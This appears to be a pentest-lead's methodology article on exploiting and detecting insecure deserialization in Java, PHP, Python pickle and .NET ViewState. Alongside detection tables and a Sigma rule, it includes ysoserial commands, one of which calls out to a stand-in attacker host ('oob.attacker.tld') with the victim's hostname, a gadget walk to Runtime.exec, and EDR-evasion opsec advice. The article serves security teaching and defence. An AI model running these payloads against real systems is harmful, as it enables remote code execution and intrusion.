# Deserialization: recognize the blob, then choose the chain

AC ED 00 05. Four magic bytes that still open more enterprise doors than any phishing kit I own. Deserialization remains the highest-yield RCE class on enterprise Java and legacy .NET estates, and it almost never announces itself: no injection string, no reflection in the response -- just a base64 blob in a cookie, a `Content-Type: application/x-java-serialized-object` header, a ViewState in a hidden field, a message on a queue. Recognition is the skill that finds the surface; gadget-chain construction is the skill that monetizes it. The teams that fail at this class fail at the first half: they do not know what serialized data looks like, so the surface is invisible no matter how many payloads they own.

I organize the surface with what I call blob lifetime. Every serialized object has a life expectancy that determines its attack value: request-scoped blobs (a ViewState validated and discarded in milliseconds) are single-shot and leave thin evidence; session-scoped blobs (a serialized session in Redis, a pickle in a cache) persist for the session TTL -- minutes to days -- and any modification you plant lives that long; and archive-scoped blobs (job queues, backups, replication channels) persist indefinitely and render wherever they are consumed. The lifetime explains a pacing rule: single-shot surfaces forgive probe mistakes, persistent surfaces do not -- a broken gadget written into a session store or a queue renders again on every consumer, and on production queues that is a poison you have to help clean up. Price the surface by lifetime before choosing the payload.

## Recognition: the inventory of serialized surfaces

Learn the magic bytes and the shapes, because each format has a distinct signature that survives encoding. Java serialization starts `AC ED 00 05` (base64 `rO0AB`) and appears in cookies, session stores, remoting headers, and occasionally URL parameters on legacy portals. PHP serialization is human-readable -- `O:8:"stdClass":1:{s:4:"name";s:5:"admin";}` -- and turns up in session cookies on custom session handlers and form blobs passed to `unserialize()`. Python pickle carries its own protocol markers and appears in Flask-signed cookies that wrap pickles (a double finding: the pickle is RCE, the signature is forgeable if the `SECRET_KEY` is weak), Celery/RQ job payloads, and cache entries. .NET ViewState is the big one: base64 in `__VIEWSTATE`, whose exploitability depends entirely on the `<machineKey>` attributes in `web.config` or machine.config. Ruby Marshal starts `04 08` and lives in cache stores and sidekiq-style payloads. Each format has a decoder -- `SerializationDumper`, `phpggc -i`, Python's `pickletools.dis` -- and decode-and-inspect before you ever fire a payload, because the class names inside the blob are the application's library inventory, and that inventory tells you which gadget families are plausible. I watched a team fire a Java collections gadget at an app using none of those libraries, trip the EDR, and lose the engagement's covertness for nothing.

```
# decode-and-inspect before any payload: the blob is the library inventory
python3 -m pickletools.dis payload.pkl
echo 'rO0AB...' | base64 -d | xxd | head -20          # Java: expect aced0005
phpggc -i                                              # enumerate PHP gadget chains
ysoserial.net -g ObjectDataProvider -f JsonSerializer -c "id" -o base64
```

## The operator decision path

The first fork is at the recognized surface. You see `rO0AB` in a remember-me cookie. The tempting option is to fire the most reliable gadget you know -- CommonsCollections6, the one that works everywhere. Wrong turn, and the reason is the decoded blob, not the payload: the blob names the classes the application actually ships, and if the collections family is absent, your payload throws a `ClassNotFoundException` stack trace into the application log and -- on hardened estates -- into the EDR's anomaly feed. The right move is decode first, inventory the classpath from the blob's own contents, and only then select from the gadget families that exist.

The second fork comes after the DNS-only proof fires. Your callback lands. The tempting option is the full command-execution payload immediately -- you have proof of the chain, execution is one regeneration away. Wrong turn on production: command execution through a deserialization chain spawns a child process from the application server, the single most alarmed-on event in host telemetry, and on an EDR-monitored estate that one process is an incident ticket with your timestamp on it. The right move is asking what the finding needs: for most programs, DNS proof plus a `ClassNotFoundException`-differential plus the architectural recommendation is a confirmed Critical. Reserve the `id`-level execution for staged environments or explicit client timing approval.

The third fork is the ViewState question on .NET. The ViewState is large, MAC-protected, and you do not have the machineKey. The tempting option is to conclude it is safe and move on. Wrong turn, because "safe today" divides into checkable states: MAC-enabled but unencrypted on an old framework is a downgrade-of-protection finding; the same key across a web farm is a single-leak-takes-all architecture finding; and `enableViewStateMac=false` anywhere is a standing Critical regardless of current exploitation. The right move is reporting the configuration state -- the config is the finding, the payload is its proof.

## Gadget-chain methodology per runtime

Java: the working method is matching the classpath, not spraying chains. From the decoded blob, identify the library versions actually present, select the gadget family that exists in that classpath (Commons-Collections 3.x versus 4.x, Commons-Beanutils, Spring's `AbstractPointcutAdvisor` family, Hibernate, Groovy), and test with a DNS-only or time-delay payload before anything that executes commands. `ObjectInputStream`'s behavior on unexpected classes is itself informative -- `ClassNotFoundException` messages name the classes that failed to resolve, which is a classpath oracle in both directions.

```
# stage 1: DNS-only proof of the chain before any command execution
java -jar ysoserial.jar CommonsCollections6 'ns $(hostname).oob.attacker.tld' > p.bin
```

The classpath-oracle arithmetic is the quiet workhorse here: a typical enterprise application resolves 200 to 800 classes per serialized stream, and a single probe payload references 10 to 30 gadget classes. Sending one probe per candidate family maps which libraries exist, because the exception text distinguishes "class not found" from "class found but instantiation blocked" -- two different walls, and only the first one is a dead end.

PHP: the phpggc catalog maps frameworks to gadget chains, and the injection point is usually a cookie or form value passed to `unserialize()`; POP-chain selection follows the same inspect-then-choose logic, and `phar://` metadata deserialization extends the surface to any filesystem function touching an attacker-supplied phar. Python: pickle means code execution unless deserialization is restricted to safe primitives -- `pickle.loads` on anything network-reachable is a design failure, and the interesting question is always where the pickle crosses from one trust zone into another; cache stores and job queues are the usual answers. .NET: ViewState exploitation is configuration-driven -- when `enableViewStateMac` is false (rare now but real on legacy farms), when the `machineKey` is leaked or set identically across a web farm, or on old .NET Framework with `validation="MD5"`, a crafted ViewState yields code execution via `ObjectStateFormatter`; `ysoserial.net -g ViewState -p NDMachineKey`-style generation with a known key is the tooling path.

## Opsec and cost accounting

This class inverts the usual noise model: the network layer is nearly silent and the host layer is decisive. A gadget probe is just a fat cookie -- no signature fires on the payload itself, and proxy logs see only a large value. The costs concentrate in three places. First, exception noise: every failed gadget throws a stack trace into the application log, and a spray of ten chains writes ten `ClassNotFoundException` families that a log-reviewing defender reads as active exploitation. Second, process telemetry: any successful execution stage is a child process under the application server, the loudest artifact in the class. Third, persistent blobs: payloads planted into session stores, caches, or job queues survive your engagement window and render on consumers you never touch. My accounting rule: every payload written to a persistent store goes into the report with a cleanup entry, and on job queues I verify with a benign marker payload. And when mapping an internal network, treat serialized protocols as privileged surfaces, because they are authenticated by network position, not cryptography. The DNS-only proof is the quietest monetized step in the class: one outbound DNS resolution from the application tier, gone from the host's view entirely. That asymmetry -- a Critical demonstrated in one DNS packet -- is why the class rewards preparation over volume.

## Failure modes and how they lie to you

The first failure is the silent rejection. You send the payload, the response is identical to a benign request, and the tempting conclusion is "signature blocked" or "not exploitable." Wrong recovery is payload mutation. Right recovery is differential diagnosis: send a payload referencing one deliberately nonexistent class. If the response changes, the parser processed your stream and the earlier silence was your gadget failing. If nothing changes, the parser likely rejected deserialization outright, and no gadget matters. One probe answers a question ten mutations cannot.

The second failure is the gadget that works and does nothing. The DNS callback fires on your test harness but never on the target. How you notice: the same binary blob succeeds locally and fails remotely with identical classpaths -- the difference is a hardened runtime (JEP 290 filtering on modern JDKs, `ObjectInputFilter` allowlists, or a `resolveClass` hook the application added). Wrong recovery is trying more gadget families, because the filter rejects by class pattern, not by exploit quality. Right recovery is reading the rejection: JDK filter rejections log a specific message, and the pattern it names tells you whether an allowlist bypass class even exists in your catalogs.

The third failure is the pickle that decodes wrong. You decode a Flask session cookie, see compressed data, assume pickle, and build payloads -- but the session is actually itsdangerous-signed JSON and the pickle lives elsewhere. How you notice: `pickletools` errors on the first bytes. Wrong recovery is force-decoding until something parses. Right recovery is treating the outer layer first -- decode the signing envelope, verify the `SECRET_KEY` strength separately, and only then hunt the real pickle surface. On one engagement the cookie was JSON but the Celery result backend three steps downstream was pickles; the tester who stopped at the cookie reported Low, and the queue behind it was the Critical.

## The report-grade confirmation standard

What makes a deserialization finding survive triage is the same discipline as any injection class: prove the chain in stages, and keep every stage reversible. My confirmation sequence: decode the blob and document the format and the classes it names; send a DNS-only or time-delay variant of the chosen gadget and capture the callback; only then execute a command whose output is visible and harmless. Record the exact payload bytes, the tool version, and the classpath assumptions in the report, because the fix verification is a replay, and a replay that fails on the wrong library version is a false negative the client will believe. And stage the impact honestly: a DNS callback on an internal-only queue is a different finding than the same callback on an internet-facing portal.

## Detection, forensics, and why this class persists

Defenders mis-prioritize this class because it produces no exploit-shaped traffic: the payload looks like a large cookie or a normal POST body, IDS signatures for gadget class names are brittle, and the execution happens inside a legitimate process (`java.exe` spawning `cmd.exe` is the EDR signal). What remains observable when the attack succeeds:

| Signal | Telemetry | Meaning | Noise |
|---|---|---|---|
| `rO0AB`/`aced0005` in cookie or body | WAF body inspection, proxy logs | Java deserialization surface found | medium |
| Exception naming gadget classes | app error log, `ClassNotFoundException` | chain probing | low |
| JVM/W3WP spawning shell interpreters | Sysmon Event ID 1, parent-child chain | successful chain execution | very low |
| Outbound DNS from app tier after blob | Sysmon Event ID 3, DNS logs | DNS-only chain proof | low |
| ViewState without MAC or on known key | config audit, `enableViewStateMac=false` | standing exploitability | none |
| Serialized POSTs to internal service | internal traffic capture | deserialization trust crossing | low |

The durable defense is architectural, not signature-based: never deserialize data that crossed a trust edge in a format that instantiates classes; move to JSON or protobuf for anything network-reachable; pin and rotate .NET machineKeys per-farm; use Java look-ahead filtering (`ObjectInputFilter` with explicit allowlists) as a migration-period compensating control; and treat serialization formats as RPC, with the same authentication and schema discipline. The persistent reality is that deserialization survives because the fix is a migration, and migrations lose to deadlines -- meanwhile the gadget catalogs only grow.

The recognition gap, seen once: on a telecom-sector engagement the remediation team closed the web-facing deserialization cookie and reported the class remediated -- the callback that still fired came from a Celery worker whose *result* payload was a pickle. The surface inventory -- every place a blob crosses a trust edge -- is the actual finding.

Deserialization is not a bug in one line of code -- it is an architecture that lets the attacker choose which classes your process loads, and until that architecture changes, every new gadget is a key you already handed out.

## The dialectic: the strongest defense, stated honestly

The strongest deserialization posture I have assessed: no native deserialization of untrusted data anywhere -- JSON with type-locked deserializers, Java codebases with a serialization filter (`jdk.serialFilter` / `ObjectInputFilter`) allowlisting exact classes, .NET services with BinaryFormatter removed at the source rather than blocked at the edge, gadget libraries purged from the runtime classpath. Stated that way, the magic-bytes story cannot happen: the filter refuses every gadget class and the classpath has no gadget.

The bypass evolution, each rung from the field. Filters die to their granularity: an allowlist permitting `java.util.HashSet` has permitted the most common gadget root. Classpath hygiene dies to the transitive dependency: the gadget library arrives through a reporting engine, and "we don't use Commons-Collections" is true of the source, false of the classpath. Type-locked JSON dies to the polymorphic type field: Jackson `@JsonTypeInfo` with default typing reintroduces attacker-controlled class selection. The honest residual risk is the authenticated attacker reaching the internal queue -- a threat-model conversation, not a patch.

## End-to-end trace: one payload, from HTTP header to shell

Follow one artifact: a serialized Java object smuggled in a cookie, ending at command execution.

1. Surface. The tester observes a cookie whose value decodes to base64 starting with `rO0AB` -- the base64 of AC ED 00 05.
2. Fingerprint. The tester sends malformed streams and reads the exceptions: `ClassNotFoundException` naming classes, stack frames naming the server.
3. Chain selection. From the classpath map, the tester picks a Commons-Collections `Transformer` chain matching the observed versions.
4. Delivery. The tester replays the request with the payload substituted for the original cookie value.
5. Gadget walk. The chain walks: `HashSet.readObject` invokes `hashCode`, then `TiedMapEntry`, then `InvokerTransformer.transform`, resolving to `Runtime.exec`.
6. Result. The output is not returned -- this is blind -- so the tester uses `sleep 20` and reads the latency.

The audit lesson: network telemetry for the chain is one normal request with a long cookie. Every hop after 4 runs inside the JVM's trusted paths -- the class survives WAFs and the fix is never at the edge.

## Actor tiers: the same stream, three opponents

Script kiddie: downloads ysoserial, fires CommonsCollections6 at every `rO0AB` cookie it finds, and pages the app team with `ClassNotFoundException` sprays before any callback lands.

Organized intrusion set: fingerprints exact library versions from error leakage, picks a chain that executes without exceptions, and confirms with a DNS callback rather than a sleep.

Advanced actor: brings a gadget chain written for the exact classpath, or plants the payload in a queue message that deserializes at boot -- dormant until the next service restart. No request ever carries the exploit; the exploit predates the exploitation.

## Detection engineering artifact: Sigma for the filter's shadow

Who reads the serialization filter's log? Almost everyone configures the filter and nobody reads its output -- yet that log is the detection surface. The rule:

```yaml
title: Java Deserialization Filter Rejection of Gadget Classes
status: experimental
logsource:
  category: application
  product: jdk   # -Djdk.serialFilter with jdk.serialDebug or filter logging
detection:
  selection:
    message|contains:
      - 'ObjectInputFilter'
      - 'REJECTED'
  condition: selection
falsepositives:
  - legacy internal services sending newly-refused legitimate classes during migration
level: high
```

False-positive budget, argued honestly: the filter log is noisy exactly once -- migration week. After stabilization, rejections are attempts to instantiate classes outside the permitted set: a broken legitimate flow or an attack. The cost you cannot waive: filter logging enabled (`-Djdk.serialDebug=reject`) -- the same flag change that closes the vulnerability. The rule is a verification instrument as much as a detector: if it never fires, the filter is probably not enabled.

## What I would hunt next

The magic-byte inventory: sweep every ingress -- cookies, headers, queues, caches -- for the serialization magic bytes of every runtime, because the estate's serialized surfaces are always larger than the architecture diagram claims.

## Proof of concept

An offline recognizer and classpath-oracle drill (`v5-poc/deserialization-attack-notes-poc.py`, stdlib only, static analysis -- nothing is unpickled, deserialized, or executed) proves the note's first half is mechanical. It classifies six capture-shaped blobs by magic signature, statically scans a protocol-2 pickle fixture's GLOBAL opcodes to extract the class references without calling `pickle.loads`, then runs the classpath oracle: four gadget families probed against a classpath fixture, two viable, two ClassNotFound walls -- so decode-and-select chooses CommonsCollections6/Spring and skips the rest. Verified output:

```
RECOGNIZE: 6 blobs inspected -> verdicts below
  [JAVA] remember_me cookie   -> aced0005 (base64 rO0AB)
  [????] mystery blob         -> no known signature
DECODE-AND-INSPECT (static opcodes only, nothing executed):
  GLOBAL references found in pickle fixture:
    subprocess.Popen         dangerous if loadable (fixture only)
    collections.OrderedDict
CLASSPATH ORACLE: 4 gadget families probed -> verdicts below
  [PRESENT] org.apache.commons.collections     -> family viable
  [ABSENT ] org.apache.commons.beanutils       -> ClassNotFound wall
VERDICT: select CommonsCollections6 / SpringAbstractPointcutAdvisor; skip the rest.
```

## The lab

`v5-lab/deserialization-attack-notes-lab.yml` is a recognition drill with a hard rule: zero `pickle.loads` or `ObjectInputStream` calls anywhere in the exercise. Decode-and-inspect practice runs on your own test blobs via `pickletools.dis` and base64/xxd magic checks; the paper exercise sweeps one app's cookies, headers, caches, and queues for the five signatures and tags every hit with its blob lifetime, consuming process, and trust edge. An embedded surface-inventory fixture shows the target output, including a Celery-result surface whose archive lifetime means a planted blob renders on every worker.

---

**Hasan Adibara** -- Pentest Team Lead (MTN Irancell), Red Team Operations, Web & Network Penetration Testing. PTES / OWASP / MITRE ATT&CK.
